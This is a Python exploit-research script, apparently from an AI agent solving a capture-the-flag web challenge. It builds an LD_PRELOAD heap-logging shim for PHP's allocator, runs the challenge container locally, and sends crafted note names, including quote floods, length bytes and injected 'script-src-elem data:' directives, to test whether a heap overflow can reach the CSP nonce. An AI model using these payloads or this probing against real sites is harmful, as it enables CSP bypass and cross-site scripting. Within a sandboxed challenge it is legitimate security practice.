#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import re
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
WORK = ROOT / "work"
JSON_OUT = ROOT / "90_nonce_zval_reference_reachability.json"
TEXT_OUT = ROOT / "90_nonce_zval_reference_reachability.out"
PRELOAD_C = WORK / "90_nonce_zval_reference_reachability.c"
PRELOAD_SO = WORK / "90_nonce_zval_reference_reachability.so"
REMOTE_LOG = "/tmp/codex90_zvalnonce.log"
CONTAINER = "xdd-codex08-zvalnonce"
BASE = "http://127.0.0.1:28080"


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


probe72 = load("probe72_for_90", "72_ldpreload_folio_alloc_logger.py")


C_SOURCE = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

struct ent { void *ptr; size_t size; };
struct hit { void *ptr; size_t size; size_t off; char text[33]; };
static struct ent ents[32768];
static __thread int guard;
static int log_fd = -2;
static void *folio_name_ptr;
static int folio_alloc_idx;

static int get_log_fd(void) {
    if (log_fd != -2) return log_fd;
    const char *path = getenv("CODEX90_LOG");
    if (!path || !*path) path = "/tmp/codex90_zvalnonce.log";
    log_fd = syscall(SYS_open, path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    return log_fd;
}

static const char *base_name(const char *s) {
    if (!s) return "?";
    const char *p = strrchr(s, '/');
    return p ? p + 1 : s;
}

static int is_folio_caller(void *caller) {
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (caller) dladdr(caller, &info);
    return info.dli_fname && strstr(base_name(info.dli_fname), "folio.so");
}

static void write_line(const char *line) {
    int fd = get_log_fd();
    if (fd >= 0 && line) syscall(SYS_write, fd, line, strlen(line));
}

static int is_hex32_at(const unsigned char *p) {
    for (int i = 0; i < 32; i++) {
        unsigned char c = p[i];
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) return 0;
    }
    return 1;
}

static void map_del(void *ptr) {
    if (!ptr) return;
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (ents[i].ptr == ptr) {
            ents[i].ptr = NULL;
            ents[i].size = 0;
            return;
        }
    }
}

static void map_set(void *ptr, size_t size) {
    if (!ptr) return;
    map_del(ptr);
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (!ents[i].ptr) {
            ents[i].ptr = ptr;
            ents[i].size = size;
            return;
        }
    }
}

static uint64_t load_u64(const unsigned char *p) {
    uint64_t v = 0;
    memcpy(&v, p, sizeof(v));
    return v;
}

static uint32_t load_u32(const unsigned char *p) {
    uint32_t v = 0;
    memcpy(&v, p, sizeof(v));
    return v;
}

static void scan_refs_for_hit(const struct hit *h) {
    char line[512];
    uint64_t target = (uint64_t)(uintptr_t)h->ptr;
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (!ents[i].ptr || ents[i].size < 8) continue;
        size_t max = ents[i].size;
        if (max > 1048576) max = 1048576;
        unsigned char *base = (unsigned char *)ents[i].ptr;
        for (size_t off = 0; off + 8 <= max; off += 8) {
            if (load_u64(base + off) != target) continue;
            uint32_t ztype = 0;
            if (off + 12 <= max) ztype = load_u32(base + off + 8);
            long block_delta = folio_name_ptr ? (long)((char *)ents[i].ptr - (char *)folio_name_ptr) : 0;
            long ref_delta = folio_name_ptr ? (long)((char *)ents[i].ptr + off - (char *)folio_name_ptr) : 0;
            snprintf(
                line,
                sizeof(line),
                "kind=ref text=%s target=%p refblk=%p refsize=%zu off=%zu block_delta=%ld ref_delta=%ld ztype=0x%08x\n",
                h->text,
                h->ptr,
                ents[i].ptr,
                ents[i].size,
                off,
                block_delta,
                ref_delta,
                ztype
            );
            write_line(line);
        }
    }
}

static void scan_hex_and_refs(void) {
    struct hit hits[128];
    size_t hit_count = 0;
    char line[512];
    for (size_t i = 0; i < sizeof(ents)/sizeof(ents[0]); i++) {
        if (!ents[i].ptr || ents[i].size < 32) continue;
        size_t max = ents[i].size;
        if (max > 1048576) max = 1048576;
        unsigned char *base = (unsigned char *)ents[i].ptr;
        for (size_t off = 0; off + 32 <= max; off++) {
            if (!is_hex32_at(base + off)) continue;
            if (hit_count < sizeof(hits)/sizeof(hits[0])) {
                hits[hit_count].ptr = ents[i].ptr;
                hits[hit_count].size = ents[i].size;
                hits[hit_count].off = off;
                memcpy(hits[hit_count].text, base + off, 32);
                hits[hit_count].text[32] = 0;
                hit_count++;
            }
            long block_delta = folio_name_ptr ? (long)((char *)ents[i].ptr - (char *)folio_name_ptr) : 0;
            long value_delta = folio_name_ptr ? (long)((char *)ents[i].ptr + off - (char *)folio_name_ptr) : 0;
            char text[33];
            memcpy(text, base + off, 32);
            text[32] = 0;
            snprintf(
                line,
                sizeof(line),
                "kind=hex32 text=%s ptr=%p size=%zu off=%zu block_delta=%ld value_delta=%ld\n",
                text,
                ents[i].ptr,
                ents[i].size,
                off,
                block_delta,
                value_delta
            );
            write_line(line);
        }
    }
    for (size_t i = 0; i < hit_count; i++) scan_refs_for_hit(&hits[i]);
}

void *_emalloc(size_t size) {
    static void *(*real_fn)(size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_emalloc");
    void *ret = real_fn ? real_fn(size) : NULL;
    if (!guard) {
        guard = 1;
        map_set(ret, size);
        if (is_folio_caller(__builtin_return_address(0))) {
            if (folio_alloc_idx >= 3) folio_alloc_idx = 0;
            if (folio_alloc_idx == 0) {
                folio_name_ptr = ret;
                char line[256];
                snprintf(line, sizeof(line), "kind=folio_first size=%zu ptr=%p\n", size, ret);
                write_line(line);
                scan_hex_and_refs();
            }
            folio_alloc_idx++;
        }
        guard = 0;
    }
    return ret;
}

void *_erealloc(void *ptr, size_t size) {
    static void *(*real_fn)(void *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_erealloc");
    void *ret = real_fn ? real_fn(ptr, size) : NULL;
    if (!guard) {
        guard = 1;
        map_del(ptr);
        map_set(ret, size);
        guard = 0;
    }
    return ret;
}

void _efree(void *ptr) {
    static void (*real_fn)(void *);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_efree");
    if (!guard) {
        guard = 1;
        map_del(ptr);
        if (ptr == folio_name_ptr) folio_name_ptr = NULL;
        guard = 0;
    }
    if (real_fn) real_fn(ptr);
}
'''


HEX_RE = re.compile(
    r"kind=hex32 text=(?P<text>[0-9a-f]{32}) ptr=(?P<ptr>\S+) size=(?P<size>\d+) off=(?P<off>\d+) "
    r"block_delta=(?P<block_delta>-?\d+) value_delta=(?P<value_delta>-?\d+)"
)
REF_RE = re.compile(
    r"kind=ref text=(?P<text>[0-9a-f]{32}) target=(?P<target>\S+) refblk=(?P<refblk>\S+) refsize=(?P<refsize>\d+) "
    r"off=(?P<off>\d+) block_delta=(?P<block_delta>-?\d+) ref_delta=(?P<ref_delta>-?\d+) ztype=0x(?P<ztype>[0-9a-fA-F]+)"
)
FOLIO_RE = re.compile(r"kind=folio_first size=(?P<size>\d+) ptr=(?P<ptr>\S+)")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(ROOT.parents[2]), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def compile_preload() -> dict:
    WORK.mkdir(exist_ok=True)
    PRELOAD_C.write_text(C_SOURCE)
    p = run(
        [
            "/Users/jeromequeck/CTF/sandbox/box",
            str(ROOT),
            "bash",
            "-lc",
            "gcc -shared -fPIC -O2 -Wall -Wextra -o work/90_nonce_zval_reference_reachability.so work/90_nonce_zval_reference_reachability.c -ldl",
        ],
        timeout=60,
    )
    if p.returncode != 0 or not PRELOAD_SO.exists():
        raise RuntimeError(f"compile failed\nstdout={p.stdout}\nstderr={p.stderr}")
    return {"stdout": p.stdout, "stderr": p.stderr, "so_size": PRELOAD_SO.stat().st_size}


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 8) -> tuple[int, dict, bytes]:
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)
    except Exception as exc:
        return 0, {"X-Codex-Error": type(exc).__name__ + ":" + str(exc)}, b""


def docker_exec(script: str, timeout: int = 20) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def start_stack() -> dict:
    for name in [CONTAINER, "xdd-codex08-local"]:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p = run(
        [
            "docker",
            "run",
            "-d",
            "--name",
            CONTAINER,
            "--platform",
            "linux/amd64",
            "-v",
            f"{PRELOAD_SO}:/tmp/codex90_preload.so:ro",
            "-e",
            "LD_PRELOAD=/tmp/codex90_preload.so",
            "-e",
            f"CODEX90_LOG={REMOTE_LOG}",
            "-e",
            "PRIVATE_RECEIPT=NHNC{codex08_local_receipt_zvalnonce}",
            "-e",
            "STAMP_DIFFICULTY=1",
            "-p",
            "28080:8080",
            "-p",
            "28081:8081",
            probe72.IMAGE,
        ],
        timeout=40,
    )
    if p.returncode != 0:
        raise RuntimeError(f"docker run failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(80):
        status, _headers, _body = req("/")
        if status == 200:
            return {"container_id": p.stdout.strip()}
        time.sleep(0.2)
    logs = run(["docker", "logs", CONTAINER], timeout=20)
    raise RuntimeError(f"stack not ready\nstdout={p.stdout}\nstderr={p.stderr}\nlogs={logs.stdout}\nlogerr={logs.stderr}")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def create_note(name: bytes, slot: str) -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=",
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def log_size() -> int:
    p = docker_exec(f"stat -c%s {REMOTE_LOG} 2>/dev/null || echo 0", timeout=10)
    try:
        return int((p.stdout.strip().splitlines() or ["0"])[-1])
    except ValueError:
        return 0


def log_from(offset: int) -> str:
    p = docker_exec(
        f"sz=$(stat -c%s {REMOTE_LOG} 2>/dev/null || echo 0); "
        f"if [ \"$sz\" -ge {offset} ]; then tail -c +{offset + 1} {REMOTE_LOG}; else cat {REMOTE_LOG}; fi",
        timeout=20,
    )
    return p.stdout


def escaped_len(data: bytes) -> int:
    total = 0
    for b in data:
        if b == ord("&"):
            total += 5
        elif b in (ord("<"), ord(">")):
            total += 4
        elif b in (ord('"'), ord("'")):
            total += 6
        else:
            total += 1
    return total


def cases() -> list[tuple[str, bytes]]:
    out: list[tuple[str, bytes]] = []
    for q in range(0, 521, 16):
        out.append((f"q{q:03d}", b"'" * q))
    for q in range(0, 519, 32):
        out.append((f"q{q:03d}_len1800", b"'" * q + (0x1800).to_bytes(2, "little")))
    out.extend(
        [
            ("known_raw", b"''''" + (0x1800).to_bytes(2, "little")),
            ("q032_short", b"'" * 32 + b"COD3XSS"),
            ("q032_directive", b"'" * 32 + b"A; script-src-elem data:; x"),
            ("q052_short", b"'" * 52 + b"COD3XSS"),
            ("q052_directive", b"'" * 52 + b"A; script-src-elem data:; x"),
            ("q224_crashband", b"'" * 224 + (0x1800).to_bytes(2, "little")),
            ("q512_max", b"'" * 512),
            ("q518_maxlen", b"'" * 518 + (0x1800).to_bytes(2, "little")),
        ]
    )
    seen = set()
    dedup = []
    for label, name in out:
        if name in seen:
            continue
        seen.add(name)
        dedup.append((label, name))
    return dedup


def parse(raw: str) -> dict:
    folios = []
    hexes = []
    refs = []
    for line in raw.splitlines():
        m = FOLIO_RE.search(line)
        if m:
            folios.append({"size": int(m.group("size")), "ptr": m.group("ptr")})
        m = HEX_RE.search(line)
        if m:
            d = m.groupdict()
            hexes.append(
                {
                    "text": d["text"],
                    "ptr": d["ptr"],
                    "size": int(d["size"]),
                    "off": int(d["off"]),
                    "block_delta": int(d["block_delta"]),
                    "value_delta": int(d["value_delta"]),
                }
            )
        m = REF_RE.search(line)
        if m:
            d = m.groupdict()
            refs.append(
                {
                    "text": d["text"],
                    "target": d["target"],
                    "refblk": d["refblk"],
                    "refsize": int(d["refsize"]),
                    "off": int(d["off"]),
                    "block_delta": int(d["block_delta"]),
                    "ref_delta": int(d["ref_delta"]),
                    "ztype": int(d["ztype"], 16),
                }
            )
    return {"raw_line_count": len(raw.splitlines()), "folios": folios, "hexes": hexes, "refs": refs}


def reachable_delta(delta: int, escaped: int) -> bool:
    return 24 <= delta <= escaped + 24


def main() -> int:
    probe72.ensure_dist_and_image()
    compile_info = compile_preload()
    start_info = start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(cases()):
            loc = create_note(name, f"codex90-{idx:03d}")
            offset = log_size()
            status, headers, body = req(loc + "&" + urllib.parse.urlencode({"carry": "C90"}), timeout=6)
            time.sleep(0.03)
            raw = log_from(offset)
            log_path = WORK / f"90_zvalnonce_{idx:03d}_{label}.log"
            log_path.write_text(raw)
            parsed = parse(raw)
            csp = headers.get("Content-Security-Policy", "")
            m = re.search(r"script-src 'nonce-([0-9a-f]{32})'", csp)
            nonce = m.group(1) if m else None
            escaped = escaped_len(name)
            matching_hexes = [h for h in parsed["hexes"] if h["text"] == nonce]
            matching_refs = [r for r in parsed["refs"] if r["text"] == nonce]
            reachable_refs = [r for r in matching_refs if reachable_delta(r["ref_delta"], escaped)]
            reachable_hexes = [h for h in matching_hexes if reachable_delta(h["value_delta"], escaped)]
            results.append(
                {
                    "label": label,
                    "name_len": len(name),
                    "escaped_len": escaped,
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "body_len": len(body),
                    "normal_nonce": nonce is not None,
                    "csp_nonce": nonce,
                    "folio": parsed["folios"],
                    "matching_hexes": matching_hexes,
                    "matching_refs": matching_refs,
                    "reachable_hexes": reachable_hexes,
                    "reachable_refs": reachable_refs,
                    "raw_line_count": parsed["raw_line_count"],
                    "log_path": str(log_path.relative_to(ROOT)),
                }
            )
    finally:
        stop_stack()

    reachable_ref_cases = [r for r in results if r["reachable_refs"]]
    reachable_hex_cases = [r for r in results if r["reachable_hexes"]]
    missing = [r for r in results if r["status"] == 200 and not r["matching_hexes"]]
    summary = {
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "reachable_ref_case_count": len(reachable_ref_cases),
        "reachable_hex_case_count": len(reachable_hex_cases),
        "missing_current_nonce_hex_count": len(missing),
        "reachable_ref_cases": reachable_ref_cases,
        "reachable_hex_cases": reachable_hex_cases,
        "missing_current_nonce_hex": missing[:20],
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))

    closest_refs = []
    for r in results:
        for ref in r["matching_refs"]:
            closest_refs.append((abs(ref["ref_delta"] - 24), ref["ref_delta"], r["label"], r["escaped_len"], ref))
    closest_refs.sort(key=lambda x: x[0])
    lines = [
        "# nonce zval/reference reachability",
        f"case_count={len(results)} status_counts={summary['status_counts']} "
        f"reachable_ref_case_count={len(reachable_ref_cases)} reachable_hex_case_count={len(reachable_hex_cases)} "
        f"missing_current_nonce_hex_count={len(missing)}",
        "closest_refs=" + json.dumps(
            [
                {
                    "label": label,
                    "escaped_len": esc,
                    "ref_delta": ref_delta,
                    "ztype": ref["ztype"],
                    "refsize": ref["refsize"],
                    "off": ref["off"],
                }
                for _dist, ref_delta, label, esc, ref in closest_refs[:20]
            ]
        ),
    ]
    if reachable_ref_cases:
        lines.append("reachable_ref_cases=" + json.dumps(reachable_ref_cases[:10], sort_keys=True))
    if reachable_hex_cases:
        lines.append("reachable_hex_cases=" + json.dumps(reachable_hex_cases[:10], sort_keys=True))
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
